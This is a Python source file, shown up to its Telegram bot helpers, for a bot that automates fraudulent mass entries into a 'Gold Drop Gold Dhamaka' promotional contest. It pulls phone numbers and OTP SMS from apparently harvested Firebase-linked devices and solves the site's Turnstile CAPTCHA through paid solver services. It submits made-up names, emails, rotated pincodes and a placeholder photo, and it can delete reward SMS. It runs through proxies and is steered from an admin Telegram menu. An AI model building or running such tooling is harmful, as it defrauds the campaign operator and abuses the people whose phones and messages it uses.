#!/usr/bin/env python3
"""
Gold Drop Gold Dhamaka - Automated Checker

Scans Firebase devices for active numbers, confirms a number with a Zomato OTP,
then runs the Gold Drop raw API flow (create -> get-start -> register -> verify-otp).
A win is decided server-side in the verify-otp response; the full decoded response
is saved and reported to Telegram. No browser automation, no state files.

No processed.txt, no burned_phones.txt. Attempt counters live in memory only and
reset when the process restarts.
"""

import os
import sys
import re
import json
import time
import random
import hashlib
import hmac
import base64
import html
import threading
import signal
import uuid
import urllib.parse
from datetime import datetime, timezone, timedelta

import requests
import urllib3
from flask import Flask, render_template, request, jsonify, redirect, url_for

# MITM proxies (e.g. ScraperAPI) re-sign TLS with an untrusted CA. Our own
# verify=False calls are intentional; suppress only the noisy warning.
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

if sys.stdout and hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8")

# ─── Data directory (Railway volume) ───────────────────────────────────────
# On Railway, set DATA_DIR to the mount path of a persistent volume. Locally it
# defaults to the current directory, so behaviour is unchanged when not deployed.
DATA_DIR = os.environ.get("DATA_DIR", os.getcwd())
os.makedirs(DATA_DIR, exist_ok=True)


def data_path(name):
    return os.path.join(DATA_DIR, name)


ENV_FILE = data_path(".env")


def load_env_file():
    """Minimal .env reader — no extra dependency."""
    values = {}
    if os.path.exists(ENV_FILE):
        try:
            with open(ENV_FILE, "r", encoding="utf-8") as handle:
                for line in handle:
                    line = line.strip()
                    if not line or line.startswith("#"):
                        continue
                    if "=" not in line:
                        # Accept a bare 2captcha key file (key only, no KEY= prefix).
                        if re.fullmatch(r"[A-Za-z0-9]{20,}", line):
                            values["TWOCAPTCHA_KEY"] = line
                        continue
                    key, value = line.split("=", 1)
                    values[key.strip()] = value.strip().strip("\"'")
        except Exception:
            pass
    return values


ENV_VALUES = load_env_file()
TWOCAPTCHA_KEY = (os.environ.get("TWOCAPTCHA_KEY", "").strip()
                  or ENV_VALUES.get("TWOCAPTCHA_KEY", "").strip()
                  or ENV_VALUES.get("KEY", "").strip())
NOCAPTCHA_KEY = (os.environ.get("NOCAPTCHA_KEY", "").strip()
                 or ENV_VALUES.get("NOCAPTCHA_KEY", "").strip())
TURNSTILE_SITEKEY = "0x4AAAAAAGE1rl5Luu7yDEl0"
TURNSTILE_URL = "https://golddropgolddhamaka.com/register"
TWOCAPTCHA_CREATE_URL = "https://api.2captcha.com/createTask"
TWOCAPTCHA_RESULT_URL = "https://api.2captcha.com/getTaskResult"
TOKEN_BUDGET = int(os.environ.get("TOKEN_BUDGET", "2000") or ENV_VALUES.get("TOKEN_BUDGET", "2000"))
TOKENS_USED = 0
TOKEN_LOCK = threading.Lock()

# ─── Solver selection ───────────────────────────────────────────────────────
# SOLVER_MODE: auto (default) | nocaptcha | sursolver | 2captcha.
# auto chain: NoCaptchaAI -> SurSolver pool -> 2captcha.
# NoCaptchaAI has a 6,000 solves/day plan and is tried first. Any error falls
# through to SurSolver, and SurSolver exhaustion falls through to 2captcha.
SOLVER_MODE = (os.environ.get("SOLVER_MODE", "").strip().lower()
               or ENV_VALUES.get("SOLVER_MODE", "").strip().lower() or "auto")
NOCAPTCHA_CREATE_URL = "https://api.nocaptchaai.com/createTask"
NOCAPTCHA_RESULT_URL = "https://api.nocaptchaai.com/getTaskResult"
NOCAPTCHA_BALANCE_URL = "https://api.nocaptchaai.com/balance"
NOCAPTCHA_POLL_SECONDS = 2
NOCAPTCHA_MAX_POLLS = 60            # ~120 s
NOCAPTCHA_USED = 0
SURSOLVER_CREATE_URL = "https://api.sursolver.com/createTask"
SURSOLVER_RESULT_URL = "https://api.sursolver.com/getTaskResult"
# SurSolver requires one of its supported user agents; a token must be replayed
# with the same UA. This Chrome 148 value is from their documented list and was
# verified live against the Gold Drop register endpoint.
SURSOLVER_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                "(KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36")
SURSOLVER_POLL_SECONDS = 3
SURSOLVER_MAX_POLLS = 40            # ~120 s, within their 180 s execution budget
SURSOLVER_WAIT_SECONDS = 30         # max wait for a key's single thread to free
SURSOLVER_KEY_STATE = {}            # key -> {"exhausted_day": ..., "lock": Lock}
SURSOLVER_CURSOR = 0
SURSOLVER_POOL_LOCK = threading.Lock()
SURSOLVER_USED = 0
LAST_SOLVER_PROVIDER = None


# ─── Configuration ──────────────────────────────────────────────────────────

GOLD_BASE = "https://golddropgolddhamaka.com"

# Telegram credentials come from the environment only (never hardcoded).
# Set TG_BOT_TOKEN / TG_CHAT_ID as env vars on the host, or in DATA_DIR/.env,
# or via the dashboard Settings page (stored in settings.json).
TG_BOT_TOKEN = (os.environ.get("TG_BOT_TOKEN", "").strip()
                or ENV_VALUES.get("TG_BOT_TOKEN", "").strip())
TG_CHAT_ID = (os.environ.get("TG_CHAT_ID", "").strip()
              or ENV_VALUES.get("TG_CHAT_ID", "").strip())

LINKS_FILE = data_path("link.txt")
HITS_FILE = data_path("gold_hits.json")
SETTINGS_FILE = data_path("settings.json")
INSTANCES_FILE = data_path("gold_instances.json")

# Observed BigCity sender: VK-BGCITY-T / VM-BGCITY-T / JM-BGCITY-T
BIGCITY_SMS_PATTERN = "BGCITY"
BIGCITY_OTP_TIMEOUT = 65
BIGCITY_POLL_INTERVAL = 3

ZOMATO_OTP_TIMEOUT = 20
ZOMATO_POLL_INTERVAL = 3

# Transport failures (proxy tunnel timeout, connection reset, etc.) are retried
# in place without consuming one of the attempts — but only before a solver
# token has been bought. A network failure after the token stage counts as a
# normal attempt so we never pay for a second token on the same attempt.
NETWORK_RETRIES = int(os.environ.get("NETWORK_RETRIES", "3")
                      or ENV_VALUES.get("NETWORK_RETRIES", "3"))
NETWORK_BACKOFF = (2, 4, 8)

NUM_WORKERS = 3
# The campaign allows a maximum of 3 registrations per mobile number per day.
# Attempts 4+ can never succeed and only waste a solver token.
ATTEMPTS_PER_NUMBER = int(os.environ.get("ATTEMPTS_PER_NUMBER", "3")
                         or ENV_VALUES.get("ATTEMPTS_PER_NUMBER", "3"))
BATCH_CODE = "KKD2LS01261026"

# Skip a device once it has this many BigCity messages dated today.
BIGCITY_DAILY_LIMIT = int(os.environ.get("BIGCITY_DAILY_LIMIT", "5")
                          or ENV_VALUES.get("BIGCITY_DAILY_LIMIT", "5"))

# Persisted device marker: devices already used today ( IST date ). Written when
# a number on the device returns the participation response, so restarts skip
# them for the rest of that day. A new calendar date makes them eligible again.
DEVICE_MARKS_FILE = data_path("device_day_marks.json")
REJECTED_PINCODES_FILE = data_path("rejected_pincodes.json")
STATS_FILE = data_path("daily_stats.json")

# Default values for every dashboard-editable setting, grouped by section.
# The Settings page reads these and /api/settings/reset restores one section.
DEFAULTS = {
    # proxy
    "proxy": "",
    "ssl_verify": True,
    # solver
    "solver_mode": "auto",
    "nocaptcha_key": "",
    "sursolver_keys": [],
    "twocaptcha_key": "",
    "token_budget": 2000,
    "network_retries": 3,
    # device / campaign
    "bigcity_daily_limit": 5,
    "bigcity_sms_pattern": "BGCITY",
    "mark_devices": True,
    "attempts_per_number": 3,
    # liveness
    "zomato_enabled": True,
    "instamart_fallback": True,
    "zomato_otp_timeout": 20,
    "zomato_poll_interval": 3,
    "instamart_otp_timeout": 20,
    "instamart_poll_interval": 3,
    "bigcity_otp_timeout": 65,
    "bigcity_poll_interval": 3,
    # reward / telegram
    "reward_watch_seconds": 90,
    "delete_reward_sms": True,
    "tg_bot_token": TG_BOT_TOKEN,
    "tg_chat_id": TG_CHAT_ID,
}
SECTIONS = {
    "proxy": ["proxy", "ssl_verify"],
    "solver": ["solver_mode", "nocaptcha_key", "sursolver_keys", "twocaptcha_key",
               "token_budget", "network_retries"],
    "device": ["bigcity_daily_limit", "bigcity_sms_pattern", "mark_devices",
               "attempts_per_number"],
    "liveness": ["zomato_enabled", "instamart_fallback", "zomato_otp_timeout",
                 "zomato_poll_interval", "instamart_otp_timeout",
                 "instamart_poll_interval", "bigcity_otp_timeout",
                 "bigcity_poll_interval"],
    "reward": ["reward_watch_seconds", "delete_reward_sms", "tg_bot_token", "tg_chat_id"],
}

# Empty ipInfo is accepted by the live endpoint. If the server ever starts
# enforcing geography, replace this with the Telangana ipInfo object from the
# original prefetch capture. Nothing else in the flow needs to change.
IP_INFO_PAYLOAD = {}

IST = timezone(timedelta(hours=5, minutes=30))

# Real pincodes inside 500001-509412 (Telangana), harvested from
# api.postalpincode.in and filtered to the live range. Rotated per registration.
PINCODES = [
    500001, 500002, 500004, 500005, 500013, 500020, 500026, 500028, 500030,
    500036, 500037, 500039, 500041, 500042, 500044, 500057, 500059, 500060,
    500066, 500074, 500080, 500083, 500084, 500093,
    501101, 501111, 501218, 501506, 501509,
    502001, 502102, 502103, 502109, 502110, 502249, 502279, 502310, 502313,
    502345, 502371,
    503001, 503002, 503003, 503111, 503112, 503174, 503185, 503230, 503301,
    504001, 504101, 504103, 504104, 504106, 504203, 504208, 504209, 504296,
    504309,
    505001, 505172, 505184, 505301, 505327, 505455,
    506002, 506003, 506008, 506013, 506134, 506135, 506145, 506303, 506330,
    506342, 506367,
    507001, 507002, 507003, 507134, 507203, 507209, 507304,
    508001, 508105, 508212, 508213, 508224, 508238, 508248, 508253, 508255,
    508278, 508284,
    509001, 509103, 509202, 509209, 509210, 509217,
]

FIRST_NAMES = [
    "Amit", "Rajesh", "Suresh", "Manoj", "Vikram", "Deepak", "Arun", "Sanjay",
    "Ramesh", "Prakash", "Rakesh", "Mukesh", "Kiran", "Anand", "Vinod",
    "Priya", "Sunita", "Kavita", "Rekha", "Neha", "Pooja", "Ritu", "Anjali",
    "Meena", "Geeta", "Savita", "Asha", "Usha", "Seema", "Nisha", "Divya",
    "Sneha", "Shruti", "Aarti", "Swati", "Komal", "Preeti", "Lata", "Mamta",
]

LAST_NAMES = [
    "Sharma", "Gupta", "Patel", "Singh", "Kumar", "Verma", "Joshi", "Mishra",
    "Agarwal", "Srivastava", "Yadav", "Chauhan", "Pandey", "Mehta", "Shah",
    "Das", "Roy", "Nair", "Reddy", "Rao", "Iyer", "Pillai", "Menon", "Naidu",
    "Chowdhury", "Bose", "Banerjee", "Kulkarni", "Desai", "Shetty",
]

EMAIL_DOMAINS = ["gmail.com", "gmail.com", "gmail.com", "outlook.com", "yahoo.com"]
SIGN_ALPHABET = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"

# 285-byte 1x1 white JPEG. Proven against Opella's register endpoint on the
# same backend. Gold Drop server acceptance is confirmed by the first live run.
TINY_JPEG = bytes([
    0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, 0x4A, 0x46, 0x49, 0x46, 0x00, 0x01,
    0x01, 0x00, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00, 0xFF, 0xDB, 0x00, 0x43,
    0x00, 0x08, 0x06, 0x06, 0x07, 0x06, 0x05, 0x08, 0x07, 0x07, 0x07, 0x09,
    0x09, 0x08, 0x0A, 0x0C, 0x14, 0x0D, 0x0C, 0x0B, 0x0B, 0x0C, 0x19, 0x12,
    0x13, 0x0F, 0x14, 0x1D, 0x1A, 0x1F, 0x1E, 0x1D, 0x1A, 0x1C, 0x1C, 0x20,
    0x24, 0x2E, 0x27, 0x20, 0x22, 0x2C, 0x23, 0x1C, 0x1C, 0x28, 0x37, 0x29,
    0x2C, 0x30, 0x31, 0x34, 0x34, 0x34, 0x1F, 0x27, 0x39, 0x3D, 0x38, 0x32,
    0x3C, 0x2E, 0x33, 0x34, 0x32, 0xFF, 0xC0, 0x00, 0x0B, 0x08, 0x00, 0x01,
    0x00, 0x01, 0x01, 0x01, 0x11, 0x00, 0xFF, 0xC4, 0x00, 0x1F, 0x00, 0x00,
    0x01, 0x05, 0x01, 0x01, 0x01, 0x01, 0x01, 0x01, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08,
    0x09, 0x0A, 0x0B, 0xFF, 0xC4, 0x00, 0xB5, 0x10, 0x00, 0x02, 0x01, 0x03,
    0x03, 0x02, 0x04, 0x03, 0x05, 0x05, 0x04, 0x04, 0x00, 0x00, 0x01, 0x7D,
    0x01, 0x02, 0x03, 0x00, 0x04, 0x11, 0x05, 0x12, 0x21, 0x31, 0x41, 0x06,
    0x13, 0x51, 0x61, 0x07, 0x22, 0x71, 0x14, 0x32, 0x81, 0x91, 0xA1, 0x08,
    0x23, 0x42, 0xB1, 0xC1, 0x15, 0x52, 0xD1, 0xF0, 0x24, 0x33, 0x62, 0x72,
    0x82, 0x09, 0x0A, 0x16, 0x17, 0x18, 0x19, 0x1A, 0x25, 0x26, 0x27, 0x28,
    0x29, 0x2A, 0x34, 0x35, 0x36, 0x37, 0x38, 0x39, 0x3A, 0x43, 0x44, 0x45,
    0x46, 0x47, 0x48, 0x49, 0x4A, 0x53, 0x54, 0x55, 0x56, 0x57, 0x58, 0x59,
    0x5A, 0x63, 0x64, 0x65, 0x66, 0x67, 0x68, 0x69, 0x6A, 0x73, 0x74, 0x75,
    0x76, 0x77, 0x78, 0x79, 0x7A, 0x83, 0x84, 0x85, 0x86, 0x87, 0x88, 0x89,
    0x8A, 0x92, 0x93, 0x94, 0x95, 0x96, 0x97, 0x98, 0x99, 0x9A, 0xA2, 0xA3,
    0xFF, 0xDA, 0x00, 0x08, 0x01, 0x01, 0x00, 0x00, 0x3F, 0x00, 0x7B, 0x94,
    0x11, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xFF, 0xD9,
])

# ─── Globals ────────────────────────────────────────────────────────────────

app = Flask(__name__)
logs = []
logs_lock = threading.Lock()
hits = []
hits_lock = threading.Lock()
ZOMATO_LOCK = threading.Lock()
ZOMATO_LAST_CALL = 0
RUNNING_FLAGS = {}
ACTIVE_THREADS = {}
PINCODE_LOCK = threading.Lock()
PINCODE_CURSOR = 0
REJECTED_PINCODES = set()

# In-memory optimisation state (no processed.txt / burned_phones.txt).
USED_NUMBERS = {}           # phone -> IST date when it was marked used
USED_NUMBERS_LOCK = threading.Lock()
CLAIMED_NUMBERS = set()     # numbers currently being worked by a worker
CLAIMED_LOCK = threading.Lock()
DEVICE_MARKS_LOCK = threading.Lock()

# Manual runner: its own isolated sessions. Never touches automatic worker state.
MANUAL_SESSIONS = {}
MANUAL_LOCK = threading.Lock()
MANUAL_TTL = 600  # seconds

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36")


def release_claim(phone):
    with CLAIMED_LOCK:
        CLAIMED_NUMBERS.discard(phone)


# ─── Random Data ────────────────────────────────────────────────────────────

def random_name():
    return "%s %s" % (random.choice(FIRST_NAMES), random.choice(LAST_NAMES))


def random_email():
    first = random.choice(FIRST_NAMES).lower()
    last = random.choice(LAST_NAMES).lower()
    digits = random.randint(10, 99999)
    style = random.randint(0, 2)
    if style == 0:
        local = "%s.%s%d" % (first, last, digits)
    elif style == 1:
        local = "%s%s%d" % (first, last, digits)
    else:
        local = "%s%d" % (first, digits)
    return "%s@%s" % (local, random.choice(EMAIL_DOMAINS))


def load_rejected_pincodes():
    """Restore the persistent pincode blacklist at startup."""
    global REJECTED_PINCODES
    try:
        if os.path.exists(REJECTED_PINCODES_FILE):
            with open(REJECTED_PINCODES_FILE, "r", encoding="utf-8") as handle:
                data = json.load(handle)
            if isinstance(data, list):
                with PINCODE_LOCK:
                    REJECTED_PINCODES = set(int(str(p)) for p in data
                                            if str(p).strip().isdigit())
    except Exception as exc:
        log("rejected pincodes load error: %s" % exc, "ERROR")


def save_rejected_pincodes():
    with open(REJECTED_PINCODES_FILE, "w", encoding="utf-8") as handle:
        json.dump(sorted(REJECTED_PINCODES), handle)


def reject_pincode(pincode):
    """Drop a pincode the server rejected, persisting it across restarts."""
    if pincode is None:
        return
    try:
        value = int(str(pincode).strip())
    except (TypeError, ValueError):
        return
    with PINCODE_LOCK:
        if value in REJECTED_PINCODES:
            return
        REJECTED_PINCODES.add(value)
        try:
            save_rejected_pincodes()
        except Exception as exc:
            log("rejected pincodes save error: %s" % exc, "ERROR")


def reset_rejected_pincodes():
    """Clear the persistent blacklist from the dashboard."""
    global REJECTED_PINCODES
    with PINCODE_LOCK:
        REJECTED_PINCODES = set()
        try:
            save_rejected_pincodes()
        except Exception as exc:
            log("rejected pincodes reset error: %s" % exc, "ERROR")


load_rejected_pincodes()


def next_pincode():
    global PINCODE_CURSOR
    with PINCODE_LOCK:
        available = [p for p in PINCODES if p not in REJECTED_PINCODES]
        if not available:
            log("All pincodes rejected; reusing full pool", "ERROR")
            available = PINCODES
        pin = available[PINCODE_CURSOR % len(available)]
        PINCODE_CURSOR += 1
        return str(pin)


# ─── Logging ────────────────────────────────────────────────────────────────

LOG_COLORS = {
    "INFO": "\x1b[90m",      # grey
    "ERROR": "\x1b[91m",     # red
    "NOREWARD": "\x1b[93m",  # amber - win_type none
    "WIN": "\x1b[92m",       # green - actual win
    "HIT": "\x1b[96m",       # cyan - reward SMS or other hit
}
ANSI_RESET = "\x1b[0m"


def log(msg, level="INFO"):
    ts = datetime.now(IST).strftime("%H:%M:%S")
    entry = "[%s] [%s] %s" % (ts, level, msg)
    color = LOG_COLORS.get(level, "")
    if color and sys.stdout.isatty():
        print(color + entry + ANSI_RESET, flush=True)
    else:
        print(entry, flush=True)
    with logs_lock:
        logs.append(entry)
        if len(logs) > 2000:
            logs.pop(0)


# ─── Telegram ───────────────────────────────────────────────────────────────

def send_telegram_alert(message):
    """Send a Telegram alert. Returns True only if Telegram confirmed delivery."""
    try:
        url = "https://api.telegram.org/bot%s/sendMessage" % get_setting("tg_bot_token", str)
        r = requests.post(url, json={
            "chat_id": get_setting("tg_chat_id", str),
            "text": message[:4000],
            "parse_mode": "HTML",
            "disable_web_page_preview": True,
        }, timeout=15)
        if r.status_code == 200 and r.json().get("ok"):
            return True
        log("TG alert rejected: %s" % r.text[:200], "ERROR")
        return False
    except Exception as exc:
        log("TG alert error: %s" % exc, "ERROR")
        return False


# ─── Telegram bot control (polling) ─────────────────────────────────────────
# The checker originally only sent outbound Telegram alerts. This section adds
# an admin-only polling bot so the user can control it from Telegram itself.
# It uses getUpdates long polling via requests only — no new dependencies.
# Admin check: only the TG_CHAT_ID value (env / settings.json) is answered;
# every other chat is ignored silently. No token, chat id, proxy URL or solver
# key is ever logged or echoed back in full.

def _tg_token():
    return str(get_setting("tg_bot_token", str) or "").strip()


def _tg_admin_chat_id():
    return str(get_setting("tg_chat_id", str) or "").strip()


# Live dashboard URL for the "Open Dashboard" web_app button (Gdx-style
# top row). Overridable via DASHBOARD_URL env; the default is this
# service's public Render URL, not a secret.
_TG_DASHBOARD_URL = (os.environ.get("DASHBOARD_URL", "") or "").strip() \
    or "https://golddrop-9t9i.onrender.com"


def _tg_post(method, payload, timeout=25):
    token = _tg_token()
    if not token:
        return None
    try:
        r = requests.post("https://api.telegram.org/bot%s/%s" % (token, method),
                          json=payload, timeout=timeout)
        data = r.json()
        if isinstance(data, dict) and not data.get("ok"):
            # e.g. a field the Bot API does not accept — log it so a
            # rejected send/edit is visible in /api/logs instead of silent.
            log("TG bot API %s rejected: %s" % (method, str(data.get("description", ""))[:120]),
                "ERROR")
        return data if isinstance(data, dict) else None
    except Exception as exc:
        log("TG bot API error: %s" % exc, "ERROR")
        return None


def _tg_reply(chat_id, text, reply_markup=None):
    payload = {
        "chat_id": chat_id,
        "text": text[:4000],
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    data = _tg_post("sendMessage", payload)
    return bool(data and data.get("ok"))


def _tg_main_keyboard():
    """Gdx-style main menu: single web_app top row, emoji buttons two
    per row, Home at the bottom. Instances / Clear Proxy are still
    reachable via /instances and /clearproxy (and from the Proxy view)."""
    def btn(text, data):
        return {"text": text, "callback_data": data}
    return {"inline_keyboard": [
        [{"text": "📱 Open Dashboard", "web_app": {"url": _TG_DASHBOARD_URL}}],
        [btn("📊 Status", "status"), btn("🔗 Links", "links")],
        [btn("▶️ Start All", "startall"), btn("⏹ Stop All", "stopall")],
        [btn("📋 Logs", "logs"), btn("🎯 Hits", "hits")],
        [btn("⚙️ Settings", "settings"), btn("🌐 Proxy", "proxy")],
        [btn("➕ Add Link", "addlink"), btn("📥 Bulk Add", "addlinks")],
        [btn("🔑 Set Proxy", "setproxy"), btn("🏠 Home", "home")],
    ]}


def _tg_styled_kb_btn(text, style=None):
    """GDX (GDX CPA) styled_kb_btn pattern: a reply-keyboard button with a
    colour style — "primary" (blue), "success" (solid green), "danger"
    (solid red). The Bot API accepts a "style" field on KeyboardButton
    (Bot API 9.0+, the same field python-telegram-bot's KeyboardButton
    sends); clients that do not support it ignore the field and show a
    plain button."""
    btn = {"text": text}
    if style:
        btn["style"] = style
    return btn


# GDX CPA main-menu keyboard (build_main_menu_keyboard pattern): 4 rows x 2
# coloured buttons, resize_keyboard=True, placeholder "Select an option
# from the menu...". NO is_persistent flag — GDX does not set one. This
# keyboard rides on EVERY plain-message bot reply (see _tg_reply_keyboard),
# exactly like GDX sends build_main_menu_keyboard() with (almost) every
# reply, so it never disappears. Add Link / Dashboard are NOT on this
# keyboard (that would break the 4x2 GDX layout); they stay on the inline
# menu (📱 Open Dashboard web_app button, ➕ Add Link) and as /addlink
# and /dashboard commands — see TG_HELP.
_TG_COMMAND_KEYBOARD = {"keyboard": [
    [_tg_styled_kb_btn("\U0001f4ca Status", "primary"),
     _tg_styled_kb_btn("\u25b6\ufe0f Start All", "success")],
    [_tg_styled_kb_btn("\U0001f517 Links", "primary"),
     _tg_styled_kb_btn("\U0001f4cb Logs", "primary")],
    [_tg_styled_kb_btn("\U0001f3af Hits", "primary"),
     _tg_styled_kb_btn("\u2699\ufe0f Settings", "success")],
    [_tg_styled_kb_btn("\u23f9 Stop All", "danger"),
     _tg_styled_kb_btn("\U0001f310 Proxy", "success")],
], "resize_keyboard": True,
    "input_field_placeholder": "Select an option from the menu..."}
_TG_KEYBOARD_COMMANDS = {
    "\U0001f4ca Status": "/status", "\u25b6\ufe0f Start All": "/startall",
    "\U0001f517 Links": "/links", "\U0001f4cb Logs": "/logs",
    "\U0001f3af Hits": "/hits", "\u2699\ufe0f Settings": "/settings",
    "\u23f9 Stop All": "/stopall", "\U0001f310 Proxy": "/proxy",
}


# Chats that have been sent the reply keyboard in this process run. The
# keyboard persists in the client once sent, so inline callbacks do not
# re-send it unless it was never sent (see _tg_handle_callback).
_TG_KB_SENT = set()


def _tg_send_command_keyboard(chat_id, text):
    """Send a message carrying the GDX main-menu reply keyboard."""
    ok = _tg_reply(chat_id, text, reply_markup=_TG_COMMAND_KEYBOARD)
    if ok:
        _TG_KB_SENT.add(str(chat_id))
    return ok


def _tg_nav_keyboard():
    """Bottom navigation for detail views, Gdx browse style."""
    return {"inline_keyboard": [
        [{"text": "⬅️ Back", "callback_data": "back"},
         {"text": "🏠 Home", "callback_data": "home"}],
    ]}


def _tg_links_keyboard(links):
    """One tappable button per Firebase link (host only), 2 per row,
    then Back / Home — like Gdx browse_view()."""
    kb = []
    row = []
    for i, url in enumerate(links):
        row.append({"text": _mask_link(url),
                    "callback_data": "link:%d" % i})
        if len(row) == 2:
            kb.append(row)
            row = []
    if row:
        kb.append(row)
    kb.append([{"text": "📥 Bulk Add", "callback_data": "addlinks"}])
    kb.append([{"text": "⬅️ Back", "callback_data": "back"},
               {"text": "🏠 Home", "callback_data": "home"}])
    return {"inline_keyboard": kb}


def _tg_instances_keyboard(instances):
    """One tappable button per worker instance, 2 per row, then Back / Home."""
    kb = []
    row = []
    for inst in instances:
        state = "▶️" if RUNNING_FLAGS.get(str(inst.get("id")), False) else "⏹"
        row.append({"text": "%s #%s" % (state, inst.get("id")),
                    "callback_data": "inst:%s" % inst.get("id")})
        if len(row) == 2:
            kb.append(row)
            row = []
    if row:
        kb.append(row)
    kb.append([{"text": "⬅️ Back", "callback_data": "back"},
               {"text": "🏠 Home", "callback_data": "home"}])
    return {"inline_keyboard": kb}


def _tg_edit_message(chat_id, message_id, text, reply_markup=None):
    """Edit a message in place, Gdx edit() style. Returns True if the
    message now shows the new text — including when Telegram says
    'message is not modified'. Returns False only when the edit really
    failed, so the caller can fall back to a fresh message."""
    if not message_id:
        return False
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "text": text[:4000],
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    data = _tg_post("editMessageText", payload)
    if data and data.get("ok"):
        return True
    desc = str((data or {}).get("description", ""))
    if "message is not modified" in desc:
        return True
    return False


def _tg_cancel_keyboard():
    return {"inline_keyboard": [
        [{"text": "Cancel", "callback_data": "cancel"}],
    ]}


def _tg_reply_keyboard(chat_id, text):
    """GDX pattern: EVERY plain-message bot reply carries the main-menu
    reply keyboard (build_main_menu_keyboard in GDX), so it never
    disappears. Used for all command replies, errors and help."""
    ok = _tg_reply(chat_id, text, reply_markup=_TG_COMMAND_KEYBOARD)
    if ok:
        _TG_KB_SENT.add(str(chat_id))
    return ok


def _tg_reply_inline(chat_id, text):
    """Reply carrying the inline main menu (with the 📱 Open Dashboard
    web_app button) — used for /start and /dashboard, where the inline
    menu is the point of the reply."""
    return _tg_reply(chat_id, text, reply_markup=_tg_main_keyboard())


# Pending one-shot input: admin taps Add Link / Set Proxy, then sends the
# value as the next plain message. Per admin chat, 5-minute timeout.
_TG_PENDING = {}
_TG_PENDING_TIMEOUT = 300


def _tg_set_pending(chat_id, kind):
    _TG_PENDING[str(chat_id)] = {"kind": kind, "ts": time.time()}


def _tg_clear_pending(chat_id):
    _TG_PENDING.pop(str(chat_id), None)


def _tg_get_pending(chat_id):
    entry = _TG_PENDING.get(str(chat_id))
    if not entry:
        return None
    if time.time() - entry.get("ts", 0) > _TG_PENDING_TIMEOUT:
        _TG_PENDING.pop(str(chat_id), None)
        return None
    return entry


def _mask_proxy(url):
    """Show only scheme + host[:port]; credentials are never printed."""
    value = str(url or "").strip()
    if not value:
        return "not set"
    try:
        parsed = urllib.parse.urlparse(value)
        host = parsed.hostname or ""
        port = ":%d" % parsed.port if parsed.port else ""
        auth = " (auth set)" if parsed.username else ""
        return "%s://%s%s%s" % (parsed.scheme or "http", host, port, auth)
    except Exception:
        return "set (unparsable)"


def _mask_secret(value):
    text = str(value or "").strip()
    if not text:
        return "not set"
    if len(text) <= 8:
        return text[:2] + "..."
    return text[:4] + "..." + text[-4:]


def _mask_link(url):
    """Firebase links identify by host only; paths are not needed."""
    try:
        parsed = urllib.parse.urlparse(str(url))
        return (parsed.hostname or str(url))[:60]
    except Exception:
        return str(url)[:60]


def _mask_phone(phone):
    text = str(phone or "").strip()
    if len(text) <= 4:
        return "****"
    return text[:2] + "****" + text[-2:]


TG_HELP = (
    "<b>Gold Drop Checker</b>\n"
    "Tap a button below, use the keyboard under the message box, or type a command.\n"
    "Add Link / Bulk Add / Dashboard are on the menu above, or /addlink url / /addlinks / /dashboard.\n"
    "/status - links, instances, running, tries/wins today\n"
    "/links - list Firebase links\n"
    "/addlink url - add one (or more) Firebase link(s) and auto-start workers\n"
    "/addlinks - add MANY Firebase links at once, one per line (/bulkadd works too)\n"
    "/instances - list worker instances\n"
    "/startall - start all workers\n"
    "/stopall - stop all workers\n"
    "/logs - last 20 log lines\n"
    "/hits - hits today and last wins\n"
    "/proxy - show proxy (masked)\n"
    "/setproxy url - save proxy to settings\n"
    "/clearproxy - remove saved proxy\n"
    "/settings - non-secret settings\n"
    "/cancel - cancel Add Link / Bulk Add / Set Proxy input"
)


def _tg_cmd_status():
    stats = today_stats()
    running = sorted(str(k) for k, v in RUNNING_FLAGS.items() if v)
    return (
        "<b>Status</b>\n"
        "Firebase links: %d\n"
        "Instances: %d\n"
        "Running: %s\n"
        "Tries today: %d | Wins: %d | No reward: %d"
        % (len(load_firebase_links()), len(load_instances()),
           ", ".join(running) if running else "none",
           stats.get("tries", 0), stats.get("wins", 0), stats.get("none", 0))
    )


def _tg_cmd_links():
    links = load_firebase_links()
    if not links:
        return "No Firebase links yet. Add one with /addlink url"
    lines = ["<b>Firebase links (%d)</b>" % len(links)]
    for i, url in enumerate(links):
        lines.append("%d. %s" % (i, html.escape(_mask_link(url))))
    return "\n".join(lines)


def _tg_cmd_instances():
    instances = load_instances()
    if not instances:
        return "No instances yet. Add a link with /addlink url, then /startall"
    lines = ["<b>Instances (%d)</b>" % len(instances)]
    for inst in instances:
        state = "Running" if RUNNING_FLAGS.get(str(inst.get("id")), False) else "Stopped"
        lines.append("#%s: %s-%s (%s)" % (inst.get("id"), inst.get("start_idx"),
                                          inst.get("end_idx"), state))
    return "\n".join(lines)


def _tg_cmd_hits():
    stats = today_stats()
    all_hits = load_hits()
    lines = ["<b>Hits</b>",
             "Total saved: %d" % len(all_hits),
             "Today - tries: %d | wins: %d | no reward: %d"
             % (stats.get("tries", 0), stats.get("wins", 0), stats.get("none", 0))]
    for hit in list(reversed(all_hits))[:3]:
        lines.append("- %s | %s | %s" % (
            html.escape(str(hit.get("win_type", "?"))),
            html.escape(_mask_phone(hit.get("phone", ""))),
            html.escape(str(hit.get("timestamp", ""))[:16])))
    return "\n".join(lines)


def _tg_cmd_logs():
    with logs_lock:
        tail = list(logs)[-20:]
    if not tail:
        return "No logs yet."
    return "<pre>%s</pre>" % html.escape("\n".join(tail))


def _tg_proxy_source():
    for key in ("RAILWAY_PROXY", "PROXY_URL", "GOLD_PROXY"):
        if os.environ.get(key, "").strip():
            return "env %s (overrides settings)" % key
    return "settings.json"


